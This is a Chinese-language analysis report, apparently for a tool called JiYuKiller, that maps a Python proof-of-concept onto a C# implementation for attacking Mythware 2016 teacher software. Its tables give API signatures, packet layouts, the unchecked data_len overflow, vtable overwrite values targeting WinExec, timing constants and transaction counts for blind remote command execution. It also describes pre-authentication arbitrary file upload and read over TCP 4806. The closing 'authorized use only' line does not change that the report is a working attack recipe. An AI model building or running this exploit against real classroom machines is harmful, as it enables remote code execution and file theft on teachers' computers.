# 09 教师机渗透能力（MythwareTeacherVuln-2016 落地）分析报告

> 实现文件：`src\JiYuKiller.Core\JiYu\TeacherVuln.cs`（本报告之外唯一新建文件，其余均为只读参考）
> 依据源码：`_src\repos\MythwareTeacherVuln-2016`（`exploit\remote_batch_rce.py`、`exploit\media_upload.py`、`exploit\media_read.py`、`exploit\mythware_poc.py`、`docs\protocol.md`、`README.md`）
> 只读参考：`src\JiYuKiller.Core\Protocol\JiYuPacket.cs`、`src\JiYuKiller.Core\Net\UdpRaw.cs`、`_analysis\03-repos-c-mythland-doc.md` §三
> 影响版本：极域 2016 豪华版 TeacherMain.exe 2.07.0.13488（x86、无 ASLR/DEP、基址 0x400000）

## 1. API 签名表

| API | 签名 | 说明 |
|---|---|---|
| `TeacherVulnEngine` | `TeacherVulnEngine(string teacherIp)` | 构造，指定教师机 IP（写进块包 @0x24 字段） |
| `TargetYear` | `public int TargetYear { get; set; } = 2016` | 2016→UDP 4705 / vtable `0x667310`；2021→UDP 4988 / `0x6b8344` |
| `Port` / `VTable` | `public int Port` / `public uint VTable` | 按 TargetYear 派生的只读属性 |
| `BlindExecAsync` | `public async Task<string> BlindExecAsync(string command, int transactions, CancellationToken ct, Action<int,int>? progress = null)` | 三阶段盲打 RCE；`command` 1-4 个 ASCII 字符；`progress(done,total)`：done=已发数据报数，total=3×transactions；返回发送统计行 |
| `MediaFs.UploadAsync` | `public static async Task<(bool ok, string err)> UploadAsync(string teacherIp, string localFile, string remotePath, int delayMs = 250, CancellationToken ct = default)` | BROW→CREATE→WRITE→RST 预认证上传；err 成功为空、失败为异常消息 |
| `MediaFs.DownloadAsync` | `public static async Task<(bool ok, byte[]? data, string err)> DownloadAsync(string teacherIp, string remotePath, CancellationToken ct = default)` | OPEN→RTER+DATA 重组预认证任意读 |

## 2. 与 PoC 行号映射表

| C# 成员 | Python 源 | 位置 | 对应关系 |
|---|---|---|---|
| `TeacherVulnEngine.BlindExecAsync` 阶段 1（type=3 创建事务） | `remote_batch_rce.py` `main()` | :163-168 | N 个 GUID 各发 `build_packet(target,g,3,0x50,0,0)`，间隔 0.012s，随后 0.6s |
| 阶段 2（type=1 V 填充溢出块） | 同上 | :172-177 | `fill=pack("<I",V)×(0x78/4)`，data_len=0x78，间隔 0.006s，随后 0.5s |
| 阶段 3（0x1c 触发帧） | 同上 | :187-190 | `make_trigger(g,command4)`，间隔 0.004s，随后 1.5s |
| 触发帧构造 | `remote_batch_rce.py` `make_trigger()` | :40-50 | 复用 `JiYuPacket.BuildBlockTrigger`（字节布局完全一致） |
| `BuildBlockPacket1440`（private） | `mythware_poc.py` `build_packet()` | :27-53 | 1440 字节、'A' 填充、@0x08 恒 1412、@0x24 点分 IP 4 字节 |
| `VTable2016=0x667310` / `B_TOTAL=0x50` | `remote_batch_rce.py` | :20-21 | WinExec IAT 0x66731c−0xc；B 事务 total |
| `FillLen=0x78` | `remote_batch_rce.py` | :127 | `--fill-len` 默认 0x78（H-B delta 0x58 调优） |
| `VTable2021=0x6b8344` / 端口 4988 | `docs/protocol.md` | :77 | 2021 版对应值（未实测） |
| `MediaFs.UploadAsync` 帧序列 | `media_upload.py` `upload_file()` | :30-47 | BROW→0.03s→CREATE→0.05s→WRITE→delay→RST |
| CREATE payload | `media_upload.py` `_create_payload()` | :24-28 | `<IIIIIIII uid,0,0,0,0,0,off_lo,off_hi>`+UTF-16LE+NUL |
| RST 断开 | `media_upload.py` | :44-46 | `SO_LINGER(1,0)` ↔ `LingerOption(true,0)` |
| `MediaFs.DownloadAsync` OPEN 帧 | `media_read.py` `open_msg()` | :21-30 | flags=0+OPEN+len=8+pw+`<II 偏移>`+UTF-16LE+NUL |
| 接收/重组循环 | `media_read.py` `read_file()` | :33-82 | 8s 截止、0.5s 软超时、RTER(0x18)+DATA(0x14) 解析 |
| 帧头 | `media_upload.py` `_send()` | :20-21 | `struct.pack("<III",0,magic,len)` ↔ 复用 `JiYuPacket.Build4806Frame` |

> 说明：任务描述中"先发 BuildBlockTrigger…再补发 0x1c 触发帧"为同一物（BuildBlockTrigger 即 0x1c 触发帧）。
> 实现按 PoC 与报告 §三.3.3② 的真实三阶段顺序：创建事务 → V 填充溢出 → 触发，否则触发帧先于溢出
> 到达时 vtable 尚未被覆盖，链不成立。

## 3. 帧布局常数表

### 3.1 UDP 块包（1440 字节，头 0x3c；`docs/protocol.md:11-25`）

| 偏移 | 长度 | 字段 | 本实现取值 |
|---|---|---|---|
| 0x00 | 4 | magic `0x424C434B`（wire `4B 43 4C 42`） | 恒 |
| 0x04 | 4 | 版本 `0x00010000` | 恒 |
| 0x08 | 4 | 长度字段 | 恒 1412（PoC 不随 data_len 变） |
| 0x0c | 16 | GUID（事务键，三阶段复用） | 每事务随机 |
| 0x1c | 4 | type | 3=创建 / 1=数据块 |
| 0x20 | 4 | 0 | 恒 |
| 0x24 | 4 | 教师本机 IP（点分 4 字节，须等于教师 IP 才进处理器） | TeacherIp |
| 0x28 | 4 | 0 | 恒 |
| 0x2c | 4 | total_size | 0x50 |
| 0x30 | 4 | 块索引（写 `buf+index*0x400`） | 0 |
| 0x34 | 4 | 序号 | 0 |
| 0x38 | 4 | data_len（**不校验 ≤0x400 → 溢出点**） | 0 或 0x78 |
| 0x3c | data_len | 数据（V 填充：`0x667310` LE 重复 30 次） | 'A' 填充 + V 区 |

### 3.2 触发包（0x1c 字节；`docs/protocol.md:33-38`）

| 偏移 | 长度 | 字段 |
|---|---|---|
| 0x00 | 1-4 | 命令 ASCII，不足 4 字节补 NUL（`JiYuPacket.BuildBlockTrigger` 处理） |
| 0x04 | 4 | 版本 `0x00010000`（首字节 NUL 截断命令） |
| 0x08 | 4 | 0 |
| 0x0c | 16 | 目标 GUID |

### 3.3 TCP 4806 帧（12 字节头：flags=0、magic、payload_len；`docs/protocol.md:56-68`）

| magic | 名称 | 方向 | payload |
|---|---|---|---|
| `0x42524F57` | BROW | 发 | 空（建立上传处理器） |
| `0x55504649` | CREATE | 发 | `+0x00` ID(uid=0x22334455)；`+0x18/+0x1c` 64 位偏移；`+0x20` UTF-16LE 路径+NUL |
| `0x55504642` | WRITE | 发 | `+0x00` ID；`+0x08` 文件数据（单帧整写） |
| `0x4F50454E` | OPEN | 发 | `+0x00` 64 位偏移(8B)；`+0x08` UTF-16LE 路径+NUL（帧内绝对偏移 0x14） |
| `0x52455452` | RTER | 收 | 0x18 字节：`+0x04` magic、`+0x0c` status、`+0x10` 64 位大小 |
| `0x44415441` | DATA | 收 | 0x14 字节头：`+0x04` magic、`+0x08` 长度(数据+8)、`+0x10` 偏移；`+0x14` 起文件数据 |

### 3.4 盲打链常数

| 常数 | 值 | 来源 |
|---|---|---|
| B_TOTAL | 0x50 | `remote_batch_rce.py:20` |
| V（2016） | 0x667310 | `remote_batch_rce.py:21`（WinExec IAT 0x66731c − 0xc） |
| V（2021） | 0x6b8344 | `docs/protocol.md:77` |
| fill_len | 0x78 | `remote_batch_rce.py:127` |
| 间隔 | 12ms / 6ms / 4ms；阶段间 600ms / 500ms / 1500ms | `remote_batch_rce.py:168,176,189,170,179,190` |
| UploadUid | 0x22334455 | `media_upload.py:34` |
| CREATE 前后间隔 | 30ms / 50ms | `media_upload.py:38,40` |
| RST 前延迟 | ≥250ms（默认 250；PoC 5ms 仅 ~17KB） | `README.md:7` |
| 单次读软超时 / 总截止 / 上限 | 0.5s / 8s / 256MB | `media_read.py:33,36,38` |

## 4. 盲打参数建议（事务数）

- PoC 默认 **N=150**（`remote_batch_rce.py:98-99`）。
- 2016 实测：**N=80 出 32 个 calc.exe、N=100 出 14 个**（`docs/analysis.md:641-676`）——命中率随堆布局波动，与系统内存占用相关。
- 建议首次 **N=150**；无命中（教师端 screen/tasklist 无进程）时加大 N 重试。
- 命令限 1-4 字符（calc/cmd/note/rce）；走文件上传链时 EXE 名 ≤4 字符、须落在教师机 PATH 内（`README.md:8,10`）。
- 上传与盲打分两步：上传后教师端必崩溃一次（`README.md:9`），须等教师重启后再发盲打链。

## 5. 局限

- **盲打无回显**：`BlindExecAsync` 只能返回发送统计，命中与否需在教师端观察进程（WinExec 窗口被分发器隐藏）。
- **2021 版未实测**：4988 端口 / vtable 0x6b8344 仅来自 `docs/protocol.md:77` 声明，结构类似但 IAT/偏移不同。
- **2016 实测数据来自原作者实验室**：堆布局（H-B delta=0x58）受 OS 版本/内存状态影响，异机命中率无法保证。
- **上传副作用**：教师端必崩溃一次；延迟 <250ms 只写壳；同名文件不截断（尾部留旧内容）；路径相对教师进程 CWD。
- **与 JiYuPacket 的分工**：块包不用 `JiYuPacket.BuildBlockPacket`（其长度字段随 data_len 变化、非 1440 字节定长，与 PoC 不一致）；触发帧、4806 帧头复用 `JiYuPacket.BuildBlockTrigger`/`Build4806Frame`；UDP 发送走 `JiYuPacket.SendUdp`（PoC 默认 plain UDP，未用 `UdpRaw` 源地址伪造——该路径仅在教师端绑 Hyper-V 虚拟网卡时需要，见 `npcap_inject_poc.py`/`udp_relay.py`，未落地）。
- **安全边界**：本地自研工具，仅限授权教学/实验环境使用。
